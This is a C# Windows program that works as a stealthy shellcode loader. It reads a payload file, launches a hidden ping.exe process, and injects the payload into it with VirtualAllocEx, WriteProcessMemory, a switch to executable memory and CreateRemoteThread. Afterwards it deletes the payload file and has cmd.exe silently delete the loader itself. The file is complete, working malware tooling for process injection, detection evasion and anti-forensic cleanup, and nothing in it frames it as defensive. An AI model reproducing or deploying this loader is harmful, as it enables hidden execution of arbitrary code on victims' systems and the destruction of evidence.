using System;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Threading;

class Program {
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr addr, UIntPtr size, uint type, uint protect);
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool WriteProcessMemory(IntPtr h, IntPtr addr, byte[] buf, UIntPtr size, out UIntPtr written);
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool VirtualProtectEx(IntPtr h, IntPtr addr, UIntPtr size, uint newProtect, out uint oldProtect);
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr attr, UIntPtr stack, IntPtr start, IntPtr param, uint flags, out uint tid);
    [DllImport("kernel32.dll")]
    static extern bool CloseHandle(IntPtr h);

    static void Main(string[] args) {
        if (args.Length < 1) return;
        string scPath = args[0];
        string self = System.Reflection.Assembly.GetExecutingAssembly().Location;
        byte[] b;
        try { b = File.ReadAllBytes(scPath); } catch { return; }
        if (b.Length == 0) return;

        ProcessStartInfo hsi = new ProcessStartInfo("ping.exe", "-n 86400 127.0.0.1");
        hsi.UseShellExecute = false;
        hsi.CreateNoWindow = true;
        hsi.WindowStyle = ProcessWindowStyle.Hidden;
        hsi.RedirectStandardOutput = true;
        hsi.RedirectStandardError = true;
        Process host;
        try { host = Process.Start(hsi); } catch { return; }
        if (host == null) return;
        Thread to = new Thread(delegate() { try { while (host.StandardOutput.ReadLine() != null) { } } catch { } });
        to.IsBackground = true; to.Start();
        Thread te = new Thread(delegate() { try { while (host.StandardError.ReadLine() != null) { } } catch { } });
        te.IsBackground = true; te.Start();
        Thread.Sleep(300);

        bool injected = false;
        IntPtr h = OpenProcess(0x1F0FFFu, false, host.Id);
        if (h != IntPtr.Zero) {
            UIntPtr size = new UIntPtr((uint)b.Length);
            IntPtr p = VirtualAllocEx(h, IntPtr.Zero, size, 0x3000, 0x04);
            if (p != IntPtr.Zero) {
                UIntPtr written;
                if (WriteProcessMemory(h, p, b, size, out written)) {
                    uint oldProtect;
                    if (VirtualProtectEx(h, p, size, 0x20, out oldProtect)) {
                        uint tid;
                        IntPtr t = CreateRemoteThread(h, IntPtr.Zero, UIntPtr.Zero, p, IntPtr.Zero, 0, out tid);
                        if (t != IntPtr.Zero) { injected = true; CloseHandle(t); }
                    }
                }
            }
            CloseHandle(h);
        }
        if (!injected) return;
        try { File.Delete(scPath); } catch { }

        try {
            ProcessStartInfo dsi = new ProcessStartInfo("cmd.exe", "/c ping -n 3 127.0.0.1 >nul & del /f /q \"" + self + "\"");
            dsi.UseShellExecute = false;
            dsi.CreateNoWindow = true;
            dsi.WindowStyle = ProcessWindowStyle.Hidden;
            Process.Start(dsi);
        } catch { }
    }
}
